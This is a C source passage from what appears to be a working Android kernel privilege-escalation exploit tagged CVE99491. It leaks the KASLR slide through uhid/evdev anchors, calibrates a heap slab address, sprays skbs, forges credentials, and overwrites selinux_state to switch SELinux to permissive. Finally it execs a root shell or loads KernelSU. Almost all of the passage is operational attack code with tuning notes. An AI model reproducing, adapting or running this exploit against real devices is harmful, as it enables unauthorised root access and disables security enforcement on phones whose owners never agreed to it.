                printf("[-] ksu: capability precondition failed (%#llx)\n",
                       caps);
                pre = 0;
            }
            fdc = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
            if (fdc >= 0) {
                (void)!read(fdc, ctx, sizeof(ctx) - 1);
                close(fdc);
            }
            if (!strstr(ctx, SELINUX_SHELL)) {
                printf("[-] ksu: domain precondition failed ('%s')\n", ctx);
                pre = 0;
            }
            if (!pre) {
                oracle_shutdown();
                if (selinux_enforce_now() != 1 &&
                    restore_enforcing_try() != 0)
                    printf("[-] ksu: enforce restore failed\n");
                return 1;
            }

            /* Re-open a permissive window on the legal shell cred.
             *
             * This used to write two zero words at sel-7 and sel-3.  sel
             * already includes +SEL_ENF_OFF, so on a profile with
             * enforcing_off == 0 those addresses are 7 and 3 bytes BEFORE
             * selinux_state+0 -- outside the object, into whatever precedes
             * it.  It did not bite on 6.6 (the preceding bytes are padding
             * the kernel never reads), but it is a hard-coded 6.6 offset in a
             * path older profiles would take with different geometry.
             *
             * The intent is simply "clear enforcing, leave initialized
             * alone": that is one 4-byte store at sel with the enforcing byte
             * zeroed and the rest of the word kept.  sel_restore_word()
             * already builds exactly that word by offset (enforcing cleared,
             * initialized set) for every layout, so reuse it instead of
             * inventing another pair of magic offsets. */
            {
                unsigned ksu_word = sel_restore_word();

                PLOG("ksu permissive word=%#x (eo=%u io=%u)\n", ksu_word,
                     g_prof.selinux_enforcing_off,
                     g_prof.selinux_initialized_off);
                for (i = 0; i < 3 && !eok; i++) {
                    int wrote = 0;

                    printf("[step] ksu-permissive try %d\n", i + 1);
                    /* Defuzz: see uchain_abs_defuzz(). */
                    if (g_uchain) {
                        if (uchain_abs_defuzz(&pa, sel, 0, (int)ksu_word) == 0)
                            wrote = 1;
                    } else if (pchain_abs_defuzz(&pa, sel, 0, (int)ksu_word,
                                                 spray_n) == 0) {
                        wrote = 1;
                    }
                    if (!wrote)
                        break;
                    usleep(1000);
                    if (selinux_enforce_now() == 0)
                        eok = 1;
                    PLOG("ksu permissive try %d enforce=%d\n", i + 1,
                         selinux_enforce_now());
                }
            }
            if (!eok) {
                printf("[-] ksu: permissive window failed\n");
                oracle_shutdown();
                if (selinux_enforce_now() != 1 &&
                    restore_enforcing_try() != 0)
                    printf("[-] ksu: enforce restore failed\n");
                return 1;
            }
            /* No pad trigger remains: disarm the system-wide kmem probe
             * before the loader runs. */
            oracle_shutdown();
            kret = ksu_boot_inline(&g_prof, &g_ksu_feat, slide, syms_path);
            if (selinux_enforce_now() != 1) {
                printf("[-] ksu: enforcing not restored (enforce=%d)\n",
                       selinux_enforce_now());
                if (restore_enforcing_try() != 0)
                    printf("[-] ksu: enforce restore failed\n");
                if (kret == 0)
                    kret = -1;
            }
            if (kret == 0) {
                printf("[+] ksu ready\n");
                return 0;
            }
            printf("[-] ksu failed\n");
            return 1;
        }

        printf("[+] exec sh in place (cred == real_cred)\n");
        PLOG("exec in place eff=%#llx\n", eff);
        oracle_shutdown();
        {
            const char *scmd = getenv("CVE99491_SHELL_CMD");

            execl("/system/bin/sh", "sh", "-c",
                  (scmd && *scmd) ? scmd :
                  "{ id; echo ---; getenforce; echo ---; "
                  "grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' "
                  "/proc/self/status; } 2>&1",
                  (char *)NULL);
        }
        fprintf(stderr, "[-] exec sh failed: %s\n", strerror(errno));
        _exit(2);
        return 1;
    }

static void usage(FILE *out, const char *p) {
    fprintf(out,
        "usage: %s [--mode=real_cred] [--ksu] [--cache] [--spray N]\n"
        "          [--spread N MS] [--cpu N] [--force-fire] [--syms PATH]\n"
        "          [--profile PATH]\n"
        "\n"
        "--mode=MODE   Select exploit mode; only real_cred is supported\n"
        "              (default and accepted value: real_cred)\n"
        "              real_cred   [verified]   forged-cred + inline KSU (full success on the verified target)\n"
        "\n"
        "  --ksu          Load KernelSU via the inline loader\n"
        "  --cache        Extract/cache ksud + kernelsu.ko only (no exploit,\n"
        "                 no KSU loading)\n"
        "  --spray N      skb spray count (profile default unless given)\n"
        "  --spread N MS  spray count and spread window\n"
        "  --cpu N        pinned CPU (0..7)\n"
        "  --force-fire   bypass the one-fire-per-boot RUN guard\n"
        "                 (a PARKED boot always refuses)\n"
        "  --syms PATH    ko-syms table (default "
        CVE99491_WORKDIR "/ko-syms-<uname release>.txt)\n"
        "  --profile PATH flat JSON kernel profile (default "
        CVE99491_PROFILE_DEFAULT ")\n"
        "  --workdir PATH           workdir override (default from profile)\n"
        "  --ksu-manager PKG        KernelSU manager package override\n"
        "  --ksu-ksud PATH          installed ksud path override\n"
        "  --ksu-bin-dir PATH       installed KSU bin dir override\n"
        "  --ksu-modules-dir PATH   installed KSU modules dir override\n"
        "  --ksu-su-compat 0|1      ksud su_compat feature (default 1)\n"
        "  --ksu-shell-adb-only 0|1 ksud shell_su_adb_only (default 0)\n"
        "  --pm-backend=MODE        PackageManager backend: auto|pm|binder\n"
        "                           (default auto; auto/pm never use binder)\n"
        "  pm-probe [PACKAGE]       binder-only diagnostic (loads --profile)\n"
        "Env: CVE99491_PROFILE, CVE99491_WORKDIR, CVE99491_KSU_MANAGER,\n"
        "     CVE99491_KSU_KSKUD, CVE99491_KSU_BIN_DIR,\n"
        "     CVE99491_KSU_MODULES_DIR, CVE99491_KSU_SU_COMPAT,\n"
        "     CVE99491_KSU_SHELL_ADB_ONLY, CVE99491_PM_BACKEND\n"
        "  -h, --help     show this help\n",
        p);
}

int main(int argc, char **argv) {
    g_t_start_ms = now_ms();
    const char *mode_name = "real_cred";
    const char *cli_pm_backend = NULL;
    const char *syms_path = NULL;
    const char *profile_path = NULL;
    const char *cli_workdir = NULL, *cli_mgr = NULL, *cli_ksud = NULL;
    const char *cli_bin = NULL, *cli_mods = NULL;
    const char *pm_probe_pkg = NULL;
    const char *env;
    const char *workdir;
    char profbuf[256];
    char defsyms[512];
    char perr[256];
    long spray_n = 0, spread_ms = 0;
    int spray_given = 0, spread_given = 0, cpu_given = 0;
    int cpu = 0, ksu = 0, cache = 0;
    int cli_su_compat = -1, cli_adb_only = -1;
    int pm_probe = 0;
    int i;

    {
        for (i = 1; i < argc; i++) {
            if (!strcmp(argv[i], "--mode") && i + 1 < argc)
                mode_name = argv[++i];
            else if (!strncmp(argv[i], "--mode=", 7))
                mode_name = argv[i] + 7;
            else if (!strcmp(argv[i], "--profile") && i + 1 < argc)
                profile_path = argv[++i];
            else if (!strncmp(argv[i], "--profile=", 10))
                profile_path = argv[i] + 10;
            else if (!strcmp(argv[i], "--workdir") && i + 1 < argc)
                cli_workdir = argv[++i];
            else if (!strcmp(argv[i], "--ksu-manager") && i + 1 < argc)
                cli_mgr = argv[++i];
            else if (!strcmp(argv[i], "--ksu-ksud") && i + 1 < argc)
                cli_ksud = argv[++i];
            else if (!strcmp(argv[i], "--ksu-bin-dir") && i + 1 < argc)
                cli_bin = argv[++i];
            else if (!strcmp(argv[i], "--ksu-modules-dir") && i + 1 < argc)
                cli_mods = argv[++i];
            else if (!strcmp(argv[i], "--ksu-su-compat") && i + 1 < argc)
                cli_su_compat = atoi(argv[++i]);
            else if (!strcmp(argv[i], "--ksu-shell-adb-only") && i + 1 < argc)
                cli_adb_only = atoi(argv[++i]);
            else if (!strcmp(argv[i], "--pm-backend") && i + 1 < argc)
                cli_pm_backend = argv[++i];
            else if (!strncmp(argv[i], "--pm-backend=", 13))
                cli_pm_backend = argv[i] + 13;
            else if (!strcmp(argv[i], "--ksu"))
                ksu = 1;
            else if (!strcmp(argv[i], "--cache"))
                cache = 1;
            else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
                usage(stdout, argv[0]);
                return 0;
            } else if (!strcmp(argv[i], "--spray") && i + 1 < argc) {
                spray_n = atol(argv[++i]);
                spray_given = 1;
            } else if (!strcmp(argv[i], "--spread") && i + 2 < argc) {
                spray_n = atol(argv[++i]);
                spread_ms = atol(argv[++i]);
                spray_given = 1;
                spread_given = 1;
            } else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) {
                cpu = atoi(argv[++i]);
                cpu_given = 1;
            } else if (!strcmp(argv[i], "--syms") && i + 1 < argc) {
                syms_path = argv[++i];
            } else if (!strcmp(argv[i], "--force-fire")) {
                g_force_fire = 1;
            } else if (!strcmp(argv[i], "pm-probe")) {
                pm_probe = 1;
                if (i + 1 < argc && argv[i + 1][0] != '-')
                    pm_probe_pkg = argv[++i];
            } else {
                usage(stderr, argv[0]);
                return 2;
            }
        }
        if (strcmp(mode_name, "real_cred") != 0) {
            fprintf(stderr, "[-] unknown mode: %s\n", mode_name);
            usage(stderr, argv[0]);
            return 2;
        }
        {
            int ncpu = cpu_count();

            if (cpu < 0 || cpu >= ncpu) {
                fprintf(stderr, "[-] --cpu must be 0..%d (this device has %d)\n",
                        ncpu - 1, ncpu);
                return 2;
            }
        }
        if (spray_n < 0 || spread_ms < 0) {
            fprintf(stderr, "[-] --spray/--spread must be non-negative\n");
            return 2;
        }
    }

    {
        const char *pb = cli_pm_backend;
        const char *epb;

        if (!pb) {
            epb = getenv("CVE99491_PM_BACKEND");
            if (epb && *epb)
                pb = epb;
        }
        if (!pb)
            pb = "auto";
        if (strcmp(pb, "auto") && strcmp(pb, "pm") && strcmp(pb, "binder")) {
            fprintf(stderr, "[-] unknown --pm-backend: %s "
                    "(use auto|pm|binder)\n", pb);
            return 2;
        }
        setenv("CVE99491_PM_BACKEND", pb, 1);
    }

    env = getenv(CVE99491_PROFILE_ENV);
    env = (env && *env) ? env : NULL;
    {
        const char *ew = getenv("CVE99491_WORKDIR");

        workdir = cli_workdir ? cli_workdir
                              : ((ew && *ew) ? ew : CVE99491_WORKDIR);
    }
    /* pm-probe works with or without a profile: an explicit/env/default
     * profile supplies the pm_* keys, otherwise the ASSUMED known-good
     * values are used with a warning. */
    if (pm_probe) {
        const char *pp = profile_path;
        char dp[256];

        if (!pp || !*pp)
            pp = env;
        if (!pp || !*pp) {
            snprintf(dp, sizeof dp, "%s/profile.json", workdir);
            if (access(dp, R_OK) == 0)
                pp = dp;
        }
        if (pp && *pp) {
            if (profile_load(pp, &g_prof, perr, sizeof perr) != 0) {
                fprintf(stderr, "[-] profile: %s\n", perr);
                return 2;
            }
            if (cli_mgr &&
                profile_override_str(g_prof.ksu_manager,
                                     sizeof(g_prof.ksu_manager),
                                     cli_mgr) != 0) {
                fprintf(stderr, "[-] invalid ksu manager: %s\n", cli_mgr);
                return 2;
            }
            return ksu_pm_probe(&g_prof, pm_probe_pkg);
        }
        return ksu_pm_probe(NULL, pm_probe_pkg);
    }
    if (!profile_path || !*profile_path) {
        if (env) {
            profile_path = env;
        } else {
            snprintf(profbuf, sizeof(profbuf), "%s/profile.json", workdir);
            profile_path = profbuf;
        }
    }
    if (profile_load(profile_path, &g_prof, perr, sizeof perr) != 0) {
        fprintf(stderr, "[-] profile: %s\n", perr);
        return 2;
    }
    /* KSU workdir/paths are device/manager-level defaults.  CLI and env
     * override them; both the profile values and the overrides must pass
     * the allowed-prefix checks. */
    if (cli_workdir || getenv("CVE99491_WORKDIR") != NULL) {
        if (profile_override_str(g_prof.ksu_workdir,
                                 sizeof(g_prof.ksu_workdir), workdir) != 0) {
            fprintf(stderr, "[-] invalid workdir: %s\n", workdir);
            return 2;
        }
    }
    {
        const char *v;

        v = cli_mgr ? cli_mgr : getenv("CVE99491_KSU_MANAGER");
        if (v && profile_override_str(g_prof.ksu_manager,
                                      sizeof(g_prof.ksu_manager), v) != 0) {
            fprintf(stderr, "[-] invalid ksu manager: %s\n", v);
            return 2;
        }
        v = cli_ksud ? cli_ksud : getenv("CVE99491_KSU_KSKUD");
        if (v && profile_override_str(g_prof.ksu_ksud_path,
                                      sizeof(g_prof.ksu_ksud_path), v) != 0) {
            fprintf(stderr, "[-] invalid ksud path: %s\n", v);
            return 2;
        }
        v = cli_bin ? cli_bin : getenv("CVE99491_KSU_BIN_DIR");
        if (v && profile_override_str(g_prof.ksu_ksu_bin_dir,
                                      sizeof(g_prof.ksu_ksu_bin_dir), v) != 0) {
            fprintf(stderr, "[-] invalid KSU bin dir: %s\n", v);
            return 2;
        }
        v = cli_mods ? cli_mods : getenv("CVE99491_KSU_MODULES_DIR");
        if (v && profile_override_str(g_prof.ksu_modules_dir,
                                      sizeof(g_prof.ksu_modules_dir), v) != 0) {
            fprintf(stderr, "[-] invalid KSU modules dir: %s\n", v);
            return 2;
        }
    }
    if (profile_paths_validate(&g_prof, perr, sizeof perr) != 0) {
        fprintf(stderr, "[-] profile paths: %s\n", perr);
        return 2;
    }
    if (profile_check_runtime(&g_prof, perr, sizeof perr) != 0) {
        fprintf(stderr, "[-] profile %s: %s\n", profile_path, perr);
        return 2;
    }
    setenv(CVE99491_PROFILE_ENV, profile_path, 1);
    {
        const char *su = getenv("CVE99491_KSU_SU_COMPAT");
        const char *adb = getenv("CVE99491_KSU_SHELL_ADB_ONLY");
        int suv = cli_su_compat >= 0 ? cli_su_compat
                                     : ((su && *su) ? atoi(su) : 1);
        int adbv = cli_adb_only >= 0 ? cli_adb_only
                                     : ((adb && *adb) ? atoi(adb) : 0);

        if ((suv != 0 && suv != 1) || (adbv != 0 && adbv != 1)) {
            fprintf(stderr, "[-] KSU feature flags must be 0 or 1\n");
            return 2;
        }
        g_ksu_feat.su_compat = suv;
        g_ksu_feat.shell_adb_only = adbv;
        setenv("CVE99491_KSU_SU_COMPAT", suv ? "1" : "0", 1);
        setenv("CVE99491_KSU_SHELL_ADB_ONLY", adbv ? "1" : "0", 1);
    }
    setenv("CVE99491_WORKDIR", g_prof.ksu_workdir, 1);
    setenv("CVE99491_KSU_MANAGER", g_prof.ksu_manager, 1);
    setenv("CVE99491_KSU_KSKUD", g_prof.ksu_ksud_path, 1);
    setenv("CVE99491_KSU_BIN_DIR", g_prof.ksu_ksu_bin_dir, 1);
    setenv("CVE99491_KSU_MODULES_DIR", g_prof.ksu_modules_dir, 1);

    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    run_paths_init(g_prof.ksu_workdir);
    /* The disarm marker is per-run: late-load.sh reads it to decide whether it
     * may kill the armed holder.  tool.log is append-only, so it cannot carry
     * this -- a previous boot's success would satisfy the gate forever.
     *
     * It must be unlinked AFTER run_paths_init(): g_run_dir still holds its
     * compile-time default before that, so a custom --workdir would leave the
     * real marker untouched and let a stale one pass the gate. */
    {
        char mk[256];

        snprintf(mk, sizeof(mk), "%s/DISARMED", g_run_dir);
        (void)unlink(mk);
        snprintf(mk, sizeof(mk), "%s/HOLDER", g_run_dir);
        (void)unlink(mk);
    }
    mkdir(g_run_dir, 0755);

    if (!syms_path || !*syms_path) {
        ksu_default_syms(&g_prof, defsyms, sizeof defsyms);
        syms_path = defsyms;
    }
    if (!spray_given)
        spray_n = g_prof.spray_count;
    if (!spread_given)
        spread_ms = g_prof.spray_spread_ms;
    if (!cpu_given)
        cpu = (int)g_prof.spray_cpu;
    if (cpu < 0 || cpu >= cpu_count()) {
        fprintf(stderr, "[-] cpu %d is not available (device has %d CPUs)\n",
                cpu, cpu_count());
        return 2;
    }

    if (cache) {
        int cr = ksu_cache_prepare(&g_prof);

        return cr == 0 ? 0 : 1;
    }
    if (ksu) {
        int syms_count = 0;
        char syms_err[64] = "";

        if (ko_syms_check(syms_path, g_prof.release, &syms_count,
                          syms_err, sizeof syms_err) != 0) {
            printf("[!] ko-syms precheck failed: %s (table %s)\n",
                   syms_err, syms_path);
            return 2;
        }
        printf("[*] ko-syms precheck: %d symbols for %s\n", syms_count,
               g_prof.release);
    }

    printf("[*] profile=%s release=%s workdir=%s label=\"%s\" verified=%u\n",
           profile_path, g_prof.release, g_prof.ksu_workdir, g_prof.label,
           g_prof.verified);
    printf("[stats] mode=%s ksu=%d cpu=%d spray=%ld spread=%ld\n",
           mode_name, ksu, cpu, spray_n, spread_ms);
    /* 预检：把这版在这台内核上"能不能跑"的前提一次打出来。
     * 现场日志因此能一眼定位分支（家族不符 / tracefs 不可用 / kallsyms 不可读），
     * 不必再来回问是哪种失败。 */
    {
        struct utsname un;
        char ufam[16] = "?", pfam[16] = "?";
        int maj = -1, min = -1, fam_ok, ini_ok = -1, have_tr, have_ks;

        if (uname(&un) == 0)
            sscanf(un.release, "%15[0-9.]", ufam);
        if (sscanf(g_prof.release, "%d.%d", &maj, &min) == 2)
            snprintf(pfam, sizeof(pfam), "%d.%d", maj, min);
        {
            char u[16] = "?";
            if (uname(&un) == 0)
                sscanf(un.release, "%d.%d", &maj, &min), snprintf(u, sizeof(u), "%d.%d", maj, min);
            fam_ok = (strcmp(u, pfam) == 0);
            snprintf(ufam, sizeof(ufam), "%s", u);
        }
        {
            int pmaj = 0, pmin = 0;
            if (sscanf(g_prof.release, "%d.%d", &pmaj, &pmin) == 2)
                ini_ok = (g_prof.selinux_initialized_off ==
                          (unsigned)((pmaj < 6 || (pmaj == 6 && pmin < 4)) ? 2 : 1));
        }
        have_tr = (access("/sys/kernel/tracing/trace_pipe", R_OK) == 0 ||
                   access("/sys/kernel/debug/tracing/trace_pipe", R_OK) == 0);
        have_ks = (access("/proc/kallsyms", R_OK) == 0);
        printf("[preflight] uname_family=%s profile_family=%s family_match=%d "
               "initialized_off=%u rule=%s tracefs=%s kallsyms=%s\n", ufam, pfam,
               fam_ok, g_prof.selinux_initialized_off,
               ini_ok < 0 ? "n/a" : (ini_ok ? "ok" : "MISMATCH"),
               have_tr ? "yes" : "no", have_ks ? "yes" : "no");
        PLOG("preflight family_match=%d init=%u init_rule=%d tracefs=%d kallsyms=%d\n",
             fam_ok, g_prof.selinux_initialized_off, ini_ok, have_tr, have_ks);

        /* 家族闸门：跑错档会写错 cred 偏移 → 能提权但随即崩溃。
         * 稳定版直接拒绝，不提供绕过开关。 */
        if (!fam_ok) {
            printf("[-] profile family %s does not match kernel %s: refusing "
                   "(offsets would be wrong)\n", pfam, ufam);
            PLOG("family mismatch: profile=%s kernel=%s -> refuse\n", pfam, ufam);
            return 2;
        }
    }

    /* Run fingerprint.  Without it a tool.log cannot be tied to a boot or a
     * build, which is exactly what made field attribution impossible:
     * we could not tell two runs apart, nor which binary/profile produced one. */
    {
        struct timespec rts;
        char iso[40] = "?";
        char boot[40] = "?";
        const char *meta = getenv("CVE99491_RUNMETA");
        FILE *bf = fopen("/proc/sys/kernel/random/boot_id", "r");

        if (bf) {
            if (fgets(boot, sizeof(boot), bf) == NULL)
                snprintf(boot, sizeof(boot), "?");
            fclose(bf);
            boot[strcspn(boot, "\n")] = '\0';
        }
        if (clock_gettime(CLOCK_REALTIME, &rts) == 0) {
            struct tm rtm;

            if (localtime_r(&rts.tv_sec, &rtm) != NULL)
                strftime(iso, sizeof(iso), "%Y-%m-%dT%H:%M:%S%z", &rtm);
        }
        printf("[run] ts=%s boot=%.8s kver=%s cpu=%d spray=%ld spread=%ld meta=%s\n",
               iso, boot, g_prof.release, cpu, spray_n, spread_ms,
               (meta && *meta) ? meta : "-");
        PLOG("run ts=%s boot=%.8s kver=%s cpu=%d spray=%ld meta=%s\n", iso,
             boot, g_prof.release, cpu, spray_n, (meta && *meta) ? meta : "-");

        /* The two profile offsets that decide whether a restore is correct.
         * rootcause-2 had to reverse-engineer these from read-back bytes
         * because no log line ever stated them. */
        PLOG("profile selinux eo=%u io=%u restore=%u in_dev=%u cred=%u "
             "spray_len=%u skb_req=%u\n",
             g_prof.selinux_enforcing_off, g_prof.selinux_initialized_off,
             g_prof.selinux_restore_value, g_prof.input_dev_size,
             g_prof.cred_bytes, g_prof.spray_len, g_prof.spray_skb_req);
    }
    {
        int gr = fire_guard();

        if (gr)
            return gr;
    }

    /* Let the input subsystem settle after boot before creating anchors.
     *
     * Only a cold boot needs the wait: once userspace has been up for a
     * while InputReader is idle and the anchors register on the first try.
     * Measured on 6.6: the unconditional 500 ms accounted for most of the
     * gap between our 2.7 s and the reference implementation's 1.7 s
     * (preflight +1 ms -> uinput trigger +704 ms in the +ms log fields).
     *
     * CVE99491_SETTLE_MS overrides the decision (0 = never wait), which
     * keeps a field run reproducible when the uptime is not representative. */
    {
        const char *sm = getenv("CVE99491_SETTLE_MS");
        long settle;

        if (sm) {
            settle = strtol(sm, NULL, 0);
        } else {
            double up = 0;
            FILE *uf = fopen("/proc/uptime", "r");

            if (uf) {
                if (fscanf(uf, "%lf", &up) != 1)
                    up = 0;
                fclose(uf);
            }
            /* 45 s is the point where InputReader has enumerated every
             * device and gone idle; below that a short wait is still worth
             * it because a failed evdev registration costs a 20 ms retry
             * plus a lost fire budget. */
            settle = up >= 45.0 ? 0 : 200;
            PLOG("settle uptime=%.1f -> %ldms\n", up, settle);
        }
        if (settle > 0)
            usleep((useconds_t)settle * 1000);
    }

    /* KASLR: worker.func low/high via throwaway anchors.  A failed evdev
     * registration is transient; retry the pair instead of aborting. */
    unsigned lo = 0, hi = 0;
    {
        int kal = 0;

        for (int attempt = 0; attempt < 5 && !kal; attempt++) {
            if (leak_word(IDX_WORKER_LO, &lo) == 0 &&
                leak_word(IDX_WORKER_HI, &hi) == 0)
                kal = 1;
            else
                usleep(20000);
        }
        if (!kal) {
            fprintf(stderr, "[-] KASLR leak failed\n");
            return 1;
        }
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - SYM_UHID_WORKER;
    printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);

    /* Host anchor base.  The direct-map high word depends on the physical
     * 4 GB window, so both halves must come from the same slot.  kmalloc-16k
     * free slots are reused LIFO, which gives a verifiable chain:
     *   H1 -> LOW1, destroy
     *   E  -> HIGH  (E lands in H1's slot), destroy
     *   HOST -> LOW; LOW == LOW1 proves HOST reused the slot, so
     *   base = (HIGH:LOW) - uhid_waitq_self. */
    struct anchor a = { .fd = -1, .evfd = -1 };
    unsigned long long base = 0;
    int calibrated = 0;
    for (int attempt = 0; attempt < 20 && !calibrated; attempt++) {
        unsigned low1 = 0, high = 0, low2 = 0;
        if (leak_word(IDX_WAITQ_LO, &low1) < 0 ||
            leak_word(IDX_WAITQ_HI, &high) < 0) {
            fprintf(stderr, "[-] base calibration leak failed\n");
            continue;
        }
        if (anchor_create(&a, IDX_WAITQ_LO) < 0) {
            anchor_close(&a);
            continue;
        }
        if (leak_read(a.fd, a.evfd, NULL, 1, &low2) < 0) {
            fprintf(stderr, "[-] host self-leak failed\n");
            anchor_close(&a);
            continue;
        }
        if (low2 != low1) {
            printf("[-] slot reuse mismatch (host %#x != first %#x), retry\n",
                   low2, low1);
            anchor_close(&a);
            continue;
        }
        base = combine_base(low2, high);
        calibrated = (base & 0x3fff) == 0;
        printf("[+] host %s low=%#x high=%#x base=%#llx aligned=%s\n",
               a.node, low2, high, base, calibrated ? "yes" : "NO");
        if (!calibrated) {
            anchor_close(&a);
            continue;
        }
    }
    if (!calibrated) {
        fprintf(stderr, "[-] could not calibrate host anchor base\n");
        return 1;
    }

    struct tool_opts o = {
        .ksu = ksu,
        .cpu = cpu,
        .spray_n = spray_n,
        .spread_ms = spread_ms,
        .syms_path = syms_path,
    };
    return run_real_cred(&a, base, slide, &o);
}
